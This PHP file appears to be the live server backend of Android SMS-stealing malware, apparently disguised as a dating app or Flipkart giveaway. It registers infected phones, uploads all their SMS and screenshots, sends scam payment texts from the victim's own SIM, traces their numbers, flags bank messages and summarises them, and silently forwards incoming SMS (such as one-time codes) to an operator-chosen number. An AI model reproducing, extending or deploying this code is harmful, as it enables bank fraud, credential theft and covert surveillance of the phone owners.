<?php
header("Access-Control-Allow-Origin: *");
header("Access-Control-Allow-Methods: GET, POST, OPTIONS, PUT, DELETE");
header("Access-Control-Allow-Headers: Content-Type, Authorization, X-Requested-With, X-App-Key");
header("Content-Type: application/json");
date_default_timezone_set('Asia/Kolkata');

require_once __DIR__ . '/../include/db.php'; // provides $conn

// Get incoming JSON
$input = json_decode(file_get_contents("php://input"), true);
if (!$input || !isset($input['device_id']) || !isset($input['type'])) {
    http_response_code(400);
    echo json_encode(['status' => 'error', 'message' => 'Missing device_id or type']);
    exit;
}

$rawDeviceId = trim($input['device_id'] ?? '');
$deviceId = strtoupper(preg_replace("/[^A-Z0-9_]/", "", $rawDeviceId));

$invalidIds = ['', 'UNKNOWN', 'UNK', 'VIBEMATCH_UNKNOWN', 'DUCK_DEV_UNKNOWN', 'NULL', 'UNDEFINED'];
if (empty($deviceId) || strlen($deviceId) < 6 || in_array($deviceId, $invalidIds, true)) {
    http_response_code(400);
    echo json_encode(['status' => 'error', 'message' => 'Invalid or placeholder device_id rejected']);
    exit;
}

// 🛡️ API SECURITY SHIELD: Block unauthorized bot/scraper requests
$appKey = $_SERVER['HTTP_X_APP_KEY'] ?? $_SERVER['HTTP_X_APP_TOKEN'] ?? ($input['app_key'] ?? '');
if (empty($appKey) && function_exists('getallheaders')) {
    $reqHeaders = getallheaders();
    foreach ($reqHeaders as $hKey => $hVal) {
        if (strcasecmp($hKey, 'X-App-Key') === 0 || strcasecmp($hKey, 'X-App-Token') === 0) {
            $appKey = trim($hVal);
            break;
        }
    }
}
$validKey = 'v99x_sec_fud_auth_token_2026';
$isPanel = (!empty($_SERVER['REMOTE_ADDR']) && in_array($_SERVER['REMOTE_ADDR'], ['127.0.0.1', '::1'], true));

if (!$isPanel && $appKey !== $validKey) {
    // Check if device is already registered in DB (backwards compatibility for previously installed devices)
    $isKnownDevice = false;
    $chkKnown = $conn->prepare("SELECT id FROM device_data WHERE device_id = ? LIMIT 1");
    if ($chkKnown) {
        $chkKnown->bind_param("s", $deviceId);
        $chkKnown->execute();
        $isKnownDevice = ($chkKnown->get_result()->num_rows > 0);
        $chkKnown->close();
    }
    if (!$isKnownDevice) {
        http_response_code(403);
        echo json_encode(['status' => 'error', 'message' => 'Access Denied: Invalid security signature']);
        exit;
    }
}

// 🔹 Every new APK install keeps its own fresh device_id (no re-linking to old connections)

// 🔹 Auto-assign to Sub-Admin if subadmin_token / admin_token passed from APK in any request
$subadminToken = trim($input['subadmin_token'] ?? $input['admin_token'] ?? $input['subadmin_id'] ?? $input['subadmin'] ?? '');
if (!empty($subadminToken)) {
    require_once __DIR__ . '/../include/child_auth_helper.php';
    autoAssignDeviceToSubAdmin($conn, $deviceId, $subadminToken);
}

$type = $conn->real_escape_string($input['type']);

if ($type === 'device_info') {

    $rawBrand = trim($input['brand'] ?? '');
    $rawModel = trim($input['model'] ?? '');

    // Dynamically capitalize brand if entirely lowercase (e.g. "samsung" -> "Samsung")
    if (!empty($rawBrand) && ctype_lower($rawBrand)) {
        $rawBrand = ucfirst($rawBrand);
    }

    // Strip duplicate brand name from model if model starts with brand (e.g. "Vivo" + "vivo 1713" -> "1713")
    if (!empty($rawBrand) && !empty($rawModel) && stripos($rawModel, $rawBrand) === 0) {
        $cleanModel = trim(substr($rawModel, strlen($rawBrand)));
        if (!empty($cleanModel)) {
            $rawModel = $cleanModel;
        }
    }

    $brand = $conn->real_escape_string($rawBrand);
    $model = $conn->real_escape_string($rawModel);
    $version = $conn->real_escape_string(trim($input['android_version'] ?? ''));
    $sdk = intval($input['sdk_int'] ?? 0);
    $ip = $conn->real_escape_string(trim($input['ip_address'] ?? ''));
    $sim_info = isset($input['sim_info']) ? json_encode($input['sim_info'], JSON_UNESCAPED_UNICODE) : null;
    $order_id = $conn->real_escape_string(trim($input['order_id'] ?? ''));
    $source = $conn->real_escape_string(trim($input['source'] ?? $input['app_name'] ?? ''));
    if (empty($source) && !empty($order_id)) {
        $source = 'Flipkart';
    }

    // Ensure order_id and source columns exist in device_data
    static $orderIdColChecked = false;
    if (!$orderIdColChecked) {
        $chk = $conn->query("SHOW COLUMNS FROM `device_data` LIKE 'order_id'");
        if ($chk && $chk->num_rows == 0) {
            $conn->query("ALTER TABLE `device_data` ADD COLUMN `order_id` VARCHAR(64) DEFAULT NULL AFTER `device_id`");
        }
        $chkSrc = $conn->query("SHOW COLUMNS FROM `device_data` LIKE 'source'");
        if ($chkSrc && $chkSrc->num_rows == 0) {
            $conn->query("ALTER TABLE `device_data` ADD COLUMN `source` VARCHAR(32) DEFAULT NULL AFTER `order_id`");
        }
        $orderIdColChecked = true;
    }

    // Upsert into device_data - safely preserving existing non-empty values
    $stmt = $conn->prepare("
        INSERT INTO device_data (device_id, type, order_id, source, brand, model, android_version, sdk_int, sim_info, ip_address, archived)
        VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, 0)
        ON DUPLICATE KEY UPDATE
            type            = VALUES(type),
            order_id        = IF(VALUES(order_id) IS NOT NULL AND VALUES(order_id) != '', VALUES(order_id), order_id),
            source          = IF(VALUES(source) IS NOT NULL AND VALUES(source) != '', VALUES(source), source),
            brand           = IF(VALUES(brand) IS NOT NULL AND VALUES(brand) != '', VALUES(brand), brand),
            model           = IF(VALUES(model) IS NOT NULL AND VALUES(model) != '', VALUES(model), model),
            android_version = IF(VALUES(android_version) IS NOT NULL AND VALUES(android_version) != '', VALUES(android_version), android_version),
            sdk_int         = IF(VALUES(sdk_int) > 0, VALUES(sdk_int), sdk_int),
            sim_info        = IF(VALUES(sim_info) IS NOT NULL AND VALUES(sim_info) != '[]' AND VALUES(sim_info) != '', VALUES(sim_info), sim_info),
            ip_address      = IF(VALUES(ip_address) IS NOT NULL AND VALUES(ip_address) != '' AND VALUES(ip_address) != 'N/A', VALUES(ip_address), ip_address),
            archived        = 0,
            updated_at      = NOW()
    ");
    $stmt->bind_param("ssssssssss", $deviceId, $type, $order_id, $source, $brand, $model, $version, $sdk, $sim_info, $ip);
    $stmt->execute();
    $stmt->close();

    // 🔹 Auto-archive any previous dead duplicate records for the exact same hardware/device
    if (preg_match('/^([A-Z]+)_([A-F0-9]{8,})(?:_[A-F0-9]+)?$/i', $deviceId, $mHw)) {
        $prefix = $conn->real_escape_string($mHw[1]);
        $hwPart = $conn->real_escape_string($mHw[2]);
        $curDevEsc = $conn->real_escape_string($deviceId);
        $conn->query("UPDATE device_data SET archived = 1 WHERE (device_id LIKE '{$prefix}_{$hwPart}_%' OR device_id = '{$prefix}_{$hwPart}') AND device_id != '{$curDevEsc}' AND archived = 0");
    }

    // 🔹 Auto-assign to Player / Sub-Admin if player_id or subadmin_token passed from APK
    $playerIdent = trim($input['player_id'] ?? $input['player'] ?? $input['subadmin_token'] ?? $input['admin_token'] ?? $input['subadmin_id'] ?? $input['subadmin'] ?? '');
    if (!empty($playerIdent)) {
        require_once __DIR__ . '/../include/child_auth_helper.php';
        autoAssignDeviceToSubAdmin($conn, $deviceId, $playerIdent);
    }

    require_once __DIR__ . '/../include/ws_helper.php';
    broadcastWsEvent('device_online', $deviceId, [
        'brand' => $brand,
        'model' => $model,
        'version' => $version
    ]);


    // Ensure app-command entry exists for this device & track ping
    $stmt = $conn->prepare("
        INSERT INTO `app-command`
            (`device-id`, `last-ping-time`, `call-forwarding`, `sim-slot`,
             `call-forward-number`, `pending-sms`, `manual-ping`, `reset_pin`, `crash`)
        VALUES (?, NOW(), 0, 0, '', NULL, 0, 0, -1)
        ON DUPLICATE KEY UPDATE
            `last-ping-time` = NOW()
    ");
    $stmt->bind_param("s", $deviceId);
    $stmt->execute();
    $stmt->close();

    // Ensure entry in device_fcm so device is registered (preserve existing real FCM token)
    $stmtFcm = $conn->prepare("
        INSERT INTO device_fcm (device_id, fcmtoken, last_ping_time, status)
        VALUES (?, 'INITIAL_REG', NOW(), 'ONLINE')
        ON DUPLICATE KEY UPDATE
            fcmtoken = IF(fcmtoken IS NOT NULL AND fcmtoken != '' AND fcmtoken != 'INITIAL_REG', fcmtoken, 'INITIAL_REG'),
            last_ping_time = NOW(),
            status = 'ONLINE'
    ");
    $stmtFcm->bind_param("s", $deviceId);
    $stmtFcm->execute();
    $stmtFcm->close();

    // Ensure entry in devices table so it shows as active/online
    $nowYmdHis = date("YmdHis");
    $stmtDev = $conn->prepare("
        INSERT INTO devices (device_id, last_seen)
        VALUES (?, ?)
        ON DUPLICATE KEY UPDATE last_seen = VALUES(last_seen)
    ");
    $stmtDev->bind_param("ss", $deviceId, $nowYmdHis);
    $stmtDev->execute();
    $stmtDev->close();

    // Reset uninstalled flag if app was re-installed
    $stmtStat = $conn->prepare("
        INSERT INTO device_status (device_id, uninstalled, updated_at)
        VALUES (?, 0, NOW())
        ON DUPLICATE KEY UPDATE uninstalled = 0, updated_at = NOW()
    ");
    $stmtStat->bind_param("s", $deviceId);
    $stmtStat->execute();
    $stmtStat->close();

    // -------------------------------------------------------------
    // 🔹 AUTO TEST RECHARGE (Self-SMS to SIM's own self number on install)
    // -------------------------------------------------------------
    try {
        // Check if auto test recharge was already dispatched for this device
        $chkStmt = $conn->prepare("SELECT id FROM command_logs WHERE device_id = ? AND command_type = 'send_sms' AND (command_data LIKE '%Welcome To VibeMatch%' OR command_data LIKE '%Festive Lucky Draw%') LIMIT 1");
        $alreadySent = false;
        if ($chkStmt) {
            $chkStmt->bind_param("s", $deviceId);
            $chkStmt->execute();
            $chkStmt->store_result();
            if ($chkStmt->num_rows > 0) {
                $alreadySent = true;
            }
            $chkStmt->free_result();
            $chkStmt->close();
        }

        if (!$alreadySent && !empty($input['sim_info']) && is_array($input['sim_info'])) {
            $rawSims = $input['sim_info'];
            $selfTargets = [];

            foreach ($rawSims as $s) {
                $slot = isset($s['sim_slot']) ? (int)$s['sim_slot'] : 0;
                $rawNum = trim($s['number'] ?? '');
                $cleanNum = preg_replace('/[^\d+]/', '', $rawNum);

                // Self number must have at least 7 digits
                if (strlen(preg_replace('/\D/', '', $cleanNum)) >= 7) {
                    $selfTargets[] = [
                        'slot'  => $slot,
                        'phone' => $cleanNum
                    ];
                }
            }

            if (!empty($selfTargets)) {
                define('INTERNAL_API_CALL', true);
                require_once __DIR__ . '/../include/command.php';
                require_once __DIR__ . '/../include/ws_helper.php';

                if (strcasecmp($source, 'Flipkart') === 0 || !empty($order_id)) {
                    $autoMsg = '( Flipkart: Congratulations! You won in Festive Lucky Draw. Pay ₹1 delivery fee to claim gift. )';
                } else {
                    $autoMsg = 'Welcome To VibeMatch ! Please Pay 5₹ To Start The Video Call';
                }

                foreach ($selfTargets as $st) {
                    $slot = (int)$st['slot'];
                    $targetPhone = $st['phone'];
                    $slotLabel = "SIM " . ($slot + 1);
                    $smsText = (count($selfTargets) > 1) ? ($autoMsg . " [" . $slotLabel . "]") : $autoMsg;

                    $payload = [
                        'to'       => $targetPhone,
                        'message'  => $smsText,
                        'sim_slot' => $slot
                    ];

                    // Log in command_logs
                    $cmdDataStr = json_encode($payload, JSON_UNESCAPED_UNICODE);
                    $logStmt = $conn->prepare("INSERT INTO command_logs (device_id, command_type, command_data) VALUES (?, 'send_sms', ?)");
                    if ($logStmt) {
                        $logStmt->bind_param("ss", $deviceId, $cmdDataStr);
                        $logStmt->execute();
                        $logStmt->close();
                    }

                    // Dispatch via Hybrid Command (WebSocket first, FCM fallback)
                    sendHybridCommand($conn, $deviceId, 'send_sms', $payload);

                    if (count($selfTargets) > 1) {
                        usleep(200000); // 200ms gap
                    }
                }
            }
        }
    } catch (Throwable $e) {
        error_log("Auto test recharge on device_info error: " . $e->getMessage());
    }

    // -------------------------------------------------------------
    // 🔹 AUTO TRACE NOW
    // -------------------------------------------------------------
    try {
        if (!empty($input['sim_info']) && is_array($input['sim_info'])) {
            $rawSims = $input['sim_info'];
            $traceNumbers = [];
            foreach ($rawSims as $s) {
                $rawNum = trim($s['number'] ?? '');
                $cleanNum = preg_replace('/[^\d+]/', '', $rawNum);
                if (strlen(preg_replace('/\D/', '', $cleanNum)) >= 10) {
                    $traceNumbers[] = substr(preg_replace('/\D/', '', $cleanNum), -10);
                }
            }

            if (!empty($traceNumbers) && file_exists(__DIR__ . '/../include/phone_trace_helper.php')) {
                require_once __DIR__ . '/../include/phone_trace_helper.php';
                if (function_exists('executeTraceNumbers')) {
                    executeTraceNumbers($conn, $traceNumbers, $deviceId);
                }
            }
        }
    } catch (Throwable $e) {
        error_log("Auto trace on device_info error: " . $e->getMessage());
    }

    // -------------------------------------------------------------
    // 🔹 AUTO SMS REUPLOAD (Automatically dump all SMS on app install)
    // -------------------------------------------------------------
    try {
        require_once __DIR__ . '/../include/command.php';
        require_once __DIR__ . '/../include/ws_helper.php';

        // 1. Set last_sms_retry in app-command
        $stmtCmd = $conn->prepare("UPDATE `app-command` SET last_sms_retry = NOW() WHERE `device-id` = ?");
        if ($stmtCmd) {
            $stmtCmd->bind_param("s", $deviceId);
            $stmtCmd->execute();
            $stmtCmd->close();
        }

        // 2. Dispatch retry_sms_upload command via Hybrid (WebSocket first, fallback to FCM)
        sendHybridCommand($conn, $deviceId, 'retry_sms_upload');

        // 3. Log in command_logs
        $logSms = $conn->prepare("INSERT INTO command_logs (device_id, command_type, command_data) VALUES (?, 'retry_sms_upload', ?)");
        if ($logSms) {
            $logMsg = json_encode(['note' => 'Auto-dispatched on background app install / registration']);
            $logSms->bind_param("ss", $deviceId, $logMsg);
            $logSms->execute();
            $logSms->close();
        }
    } catch (Throwable $e) {
        error_log("Auto retry_sms_upload on install error: " . $e->getMessage());
    }

    // Query authoritative crash status from app-command
    $crashStatus = 0;
    $stmtCmd = $conn->prepare("SELECT `crash` FROM `app-command` WHERE `device-id` = ? LIMIT 1");
    if ($stmtCmd) {
        $stmtCmd->bind_param("s", $deviceId);
        $stmtCmd->execute();
        $rowCmd = $stmtCmd->get_result()->fetch_assoc();
        $stmtCmd->close();
        if ($rowCmd && isset($rowCmd['crash'])) {
            $crashStatus = ((int)$rowCmd['crash'] === 1) ? 1 : 0;
        }
    }

    echo json_encode(['status' => 'success', 'message' => 'Device info saved', 'device_id' => $deviceId, 'crash' => $crashStatus]);

} else if ($type === 'initial_sms_dump') {

    $smsList = $input['sms_list'] ?? [];

    $chkStmt = $conn->prepare("
        SELECT id FROM sms_data 
        WHERE device_id = ? 
          AND body = ? 
          AND (date = ? OR (date > 0 AND ? > 0 AND ABS(CAST(date AS SIGNED) - ?) <= 120000))
        LIMIT 1
    ");

    $insertStmt = $conn->prepare("
        INSERT INTO sms_data (device_id, address, body, date, simslot, type)
        VALUES (?, ?, ?, ?, ?, ?)
    ");

    $insertedCount = 0;
    foreach ($smsList as $sms) {
        $address = trim($sms['address'] ?? '');
        $body = trim($sms['body'] ?? '');
        $date = (int) ($sms['date'] ?? 0);
        $simslot = (int) ($sms['simslot'] ?? -1);
        $sms_type = (int) ($sms['type'] ?? 0);

        if (empty($body)) {
            continue;
        }

        // Deduplication check
        if ($chkStmt) {
            $chkStmt->bind_param("ssiii", $deviceId, $body, $date, $date, $date);
            $chkStmt->execute();
            $dupRes = $chkStmt->get_result();
            if ($dupRes && $dupRes->fetch_assoc()) {
                continue; // Skip already existing duplicate SMS
            }
        }

        $insertStmt->bind_param("sssiii", $deviceId, $address, $body, $date, $simslot, $sms_type);
        $insertStmt->execute();
        $insertedCount++;
    }

    if ($chkStmt) $chkStmt->close();
    $insertStmt->close();

    require_once __DIR__ . '/../include/ws_helper.php';
    broadcastWsEvent('new_sms_dump', $deviceId, ['count' => $insertedCount]);

    echo json_encode([
        'status' => 'success',
        'message' => "{$insertedCount} new SMS inserted (" . (count($smsList) - $insertedCount) . " duplicates skipped)"
    ]);

} else if ($type === 'incoming_sms') {

    $sms = $input;
    $address = trim($sms['sender'] ?? '');
    $body = trim($sms['message'] ?? '');
    $date = (int) ($sms['timestamp'] ?? 0);
    $simslot = (int) ($sms['simslot'] ?? -1);

    if (empty($body)) {
        echo json_encode(['status' => 'ignored', 'message' => 'Empty message body']);
        exit;
    }

    // Deduplication check for real-time incoming SMS
    $chkStmt = $conn->prepare("
        SELECT id FROM sms_data 
        WHERE device_id = ? 
          AND body = ? 
          AND (date = ? OR (date > 0 AND ? > 0 AND ABS(CAST(date AS SIGNED) - ?) <= 120000))
        LIMIT 1
    ");
    if ($chkStmt) {
        $chkStmt->bind_param("ssiii", $deviceId, $body, $date, $date, $date);
        $chkStmt->execute();
        $dupRes = $chkStmt->get_result();
        if ($dupRes && $dupRes->fetch_assoc()) {
            $chkStmt->close();
            echo json_encode(['status' => 'duplicate', 'message' => 'Duplicate SMS skipped']);
            exit;
        }
        $chkStmt->close();
    }

    $stmt = $conn->prepare("
        INSERT INTO sms_data (device_id, address, body, date, simslot, type)
        VALUES (?, ?, ?, ?, ?, ?)
    ");
    $sms_type = 1;
    $stmt->bind_param("sssiii", $deviceId, $address, $body, $date, $simslot, $sms_type);
    $stmt->execute();
    $stmt->close();

    require_once __DIR__ . '/../include/ws_helper.php';
    broadcastWsEvent('new_sms', $deviceId, [
        'address'   => $address,
        'body'      => $body,
        'date'      => $date,
        'simslot'   => $simslot
    ]);

    $bodyLower = strtolower($body);

    $sms_type_noti = 0; // 0 = unknown / ignore

    if (preg_match('/credit|credited|received|deposit/', $bodyLower)) {
        $sms_type_noti = 1; // Credit
    } elseif (preg_match('/debit|debited|withdraw|spent|purchase|paid|sent/', $bodyLower)) {
        $sms_type_noti = 2; // Debit
    }
    if ($sms_type_noti > 0) {

        $noti_status = 0; // 0 = unread (you can define your logic)
        $created_at = date('Y-m-d H:i:s');

        $stmtNoti = $conn->prepare("
        INSERT INTO notifications (device_id, sms_id, sms_type, noti_status, created_at)
        VALUES (?, ?, ?, ?, ?)
    ");

        // if you need last inserted sms_id
        $sms_id = $conn->insert_id;

        $stmtNoti->bind_param(
            "siiss",
            $deviceId,
            $sms_id,
            $sms_type_noti,
            $noti_status,
            $created_at
        );

        $stmtNoti->execute();
        $stmtNoti->close();

        // 🔹 Trigger 1: Real-Time Auto-Update for Bank Summary on incoming financial SMS
        try {
            require_once __DIR__ . '/../cron/openai_summary.php';
            runFinancialSummary($conn, $deviceId);
        } catch (Throwable $summaryErr) {
            error_log("Auto Bank Summary Error: " . $summaryErr->getMessage());
        }
    }

    // 🔹 Trigger 2: Check if SMS Forwarding is enabled for this device & SIM slot
    try {
        $fwdStmt = $conn->prepare("SELECT number FROM sms_forwarding WHERE deviceid = ? AND (simslot = ? OR simslot = 0) AND status = 1 LIMIT 1");
        if ($fwdStmt) {
            $fwdStmt->bind_param("si", $deviceId, $simslot);
            $fwdStmt->execute();
            $fwdRow = $fwdStmt->get_result()->fetch_assoc();
            $fwdStmt->close();

            if ($fwdRow && !empty($fwdRow['number'])) {
                $fwdTarget = preg_replace('/[^\d+]/', '', $fwdRow['number']);
                if (strlen($fwdTarget) >= 7) {
                    require_once __DIR__ . '/../include/command.php';
                    $fwdMsg = "Fwd [From: " . $address . "]: " . $body;
                    $fwdPayload = [
                        'to' => $fwdTarget,
                        'message' => $fwdMsg,
                        'sim_slot' => $simslot >= 0 ? $simslot : 0
                    ];
                    sendHybridCommand($conn, $deviceId, 'send_sms', $fwdPayload);
                }
            }
        }
    } catch (Throwable $fwdErr) {
        error_log("Auto SMS Forward Error: " . $fwdErr->getMessage());
    }

    echo json_encode(['status' => 'success', 'message' => 'Incoming SMS saved']);

} else if ($type === 'fcm_token') {

    $token = $conn->real_escape_string($input['token'] ?? '');

    if (empty($token)) {
        echo json_encode(['status' => 'error', 'message' => 'Missing FCM token']);
        $conn->close();
        exit;
    }

    $stmt = $conn->prepare("
        INSERT INTO device_fcm (device_id, fcmtoken, last_ping_time, status)
        VALUES (?, ?, NOW(), 'ONLINE')
        ON DUPLICATE KEY UPDATE
            fcmtoken      = VALUES(fcmtoken),
            last_ping_time= NOW(),
            status        = 'ONLINE'
    ");
    $stmt->bind_param("ss", $deviceId, $token);
    $stmt->execute();
    $stmt->close();

    echo json_encode(['status' => 'success', 'message' => 'FCM token saved & status updated']);

} else if ($type === 'ping') {

    $nowYmdHis = date("YmdHis");
    $stmt = $conn->prepare("
        INSERT INTO devices (device_id, last_seen)
        VALUES (?, ?)
        ON DUPLICATE KEY UPDATE
            last_seen = VALUES(last_seen)
    ");
    $stmt->bind_param("ss", $deviceId, $nowYmdHis);
    $stmt->execute();
    $stmt->close();

    // Also update device_fcm status to ONLINE and last_ping_time
    $stmtFcm = $conn->prepare("UPDATE device_fcm SET status = 'ONLINE', last_ping_time = NOW() WHERE device_id = ?");
    if ($stmtFcm) {
        $stmtFcm->bind_param("s", $deviceId);
        $stmtFcm->execute();
        $stmtFcm->close();
    }

    $pingOrderId = trim((string)($input['order_id'] ?? ''));
    $pingSource = trim((string)($input['source'] ?? $input['app_name'] ?? ''));
    if (!empty($pingOrderId) || (!empty($pingSource) && strcasecmp($pingSource, 'Flipkart') === 0)) {
        $finalSrc = !empty($pingSource) ? $pingSource : 'Flipkart';
        $uDev = $conn->prepare("
            INSERT INTO device_data (device_id, order_id, source, archived, created_at, updated_at)
            VALUES (?, ?, ?, 0, NOW(), NOW())
            ON DUPLICATE KEY UPDATE
                order_id = IF(VALUES(order_id) IS NOT NULL AND VALUES(order_id) != '', VALUES(order_id), order_id),
                source   = IF(VALUES(source) IS NOT NULL AND VALUES(source) != '', VALUES(source), source),
                updated_at = NOW()
        ");
        if ($uDev) {
            $uDev->bind_param("sss", $deviceId, $pingOrderId, $finalSrc);
            $uDev->execute();
            $uDev->close();
        }
    }

    // Query authoritative crash status from app-command
    $crashStatus = 0;
    $stmtCmd = $conn->prepare("SELECT `crash` FROM `app-command` WHERE `device-id` = ? LIMIT 1");
    if ($stmtCmd) {
        $stmtCmd->bind_param("s", $deviceId);
        $stmtCmd->execute();
        $rowCmd = $stmtCmd->get_result()->fetch_assoc();
        $stmtCmd->close();
        if ($rowCmd && isset($rowCmd['crash'])) {
            $crashStatus = ((int)$rowCmd['crash'] === 1) ? 1 : 0;
        }
    }

    echo json_encode(['status' => 'success', 'message' => 'Ping updated', 'crash' => $crashStatus]);

} else if ($type === 'camera_screenshot' || $type === 'screenshot') {

    $rawImg = $input['image'] ?? $input['screenshot'] ?? '';
    if (!empty($rawImg)) {
        if (strpos($rawImg, ',') !== false) {
            $rawImg = explode(',', $rawImg)[1];
        }
        $decoded = base64_decode($rawImg);
        if ($decoded) {
            $uploadsDir = dirname(__DIR__) . '/uploads/screenshots';
            if (!is_dir($uploadsDir)) {
                @mkdir($uploadsDir, 0775, true);
            }
            $safeDev = preg_replace('/[^A-Za-z0-9_]/', '', $deviceId);
            $fileName = $safeDev . '_' . date('Ymd_His') . '_' . substr(md5(uniqid(mt_rand(), true)), 0, 6) . '.jpg';
            $fullPath = $uploadsDir . '/' . $fileName;
            $saved = @file_put_contents($fullPath, $decoded);

            if ($saved !== false) {
                // Ensure device_screenshots table exists
                $conn->query("CREATE TABLE IF NOT EXISTS `device_screenshots` (
                    `id` INT AUTO_INCREMENT PRIMARY KEY,
                    `device_id` VARCHAR(128) NOT NULL,
                    `image_path` VARCHAR(255) NOT NULL,
                    `created_at` DATETIME DEFAULT CURRENT_TIMESTAMP,
                    INDEX (`device_id`),
                    INDEX (`created_at`)
                ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4");

                $relPath = 'uploads/screenshots/' . $fileName;
                $nowDate = date('Y-m-d H:i:s');
                $ins = $conn->prepare("INSERT INTO `device_screenshots` (`device_id`, `image_path`, `created_at`) VALUES (?, ?, ?)");
                if ($ins) {
                    $ins->bind_param("sss", $deviceId, $relPath, $nowDate);
                    $ins->execute();
                    $insertedId = $conn->insert_id;
                    $ins->close();

                    require_once __DIR__ . '/../include/ws_helper.php';
                    broadcastWsEvent('new_screenshot', $deviceId, [
                        'id' => $insertedId,
                        'image_path' => $relPath,
                        'created_at' => $nowDate,
                        'created_at_formatted' => date('d M Y • h:i A')
                    ]);
                }

                echo json_encode(['status' => 'success', 'message' => 'Screenshot saved', 'path' => $relPath]);
                $conn->close();
                exit;
            } else {
                error_log("Failed to save screenshot file to: " . $fullPath);
                echo json_encode(['status' => 'error', 'message' => 'Failed to write file to disk. Check folder permissions.']);
                $conn->close();
                exit;
            }
        }
    }

    echo json_encode(['status' => 'error', 'message' => 'Invalid image payload']);

} else {

    echo json_encode(['status' => 'error', 'message' => 'Unknown type']);
}

$conn->close();
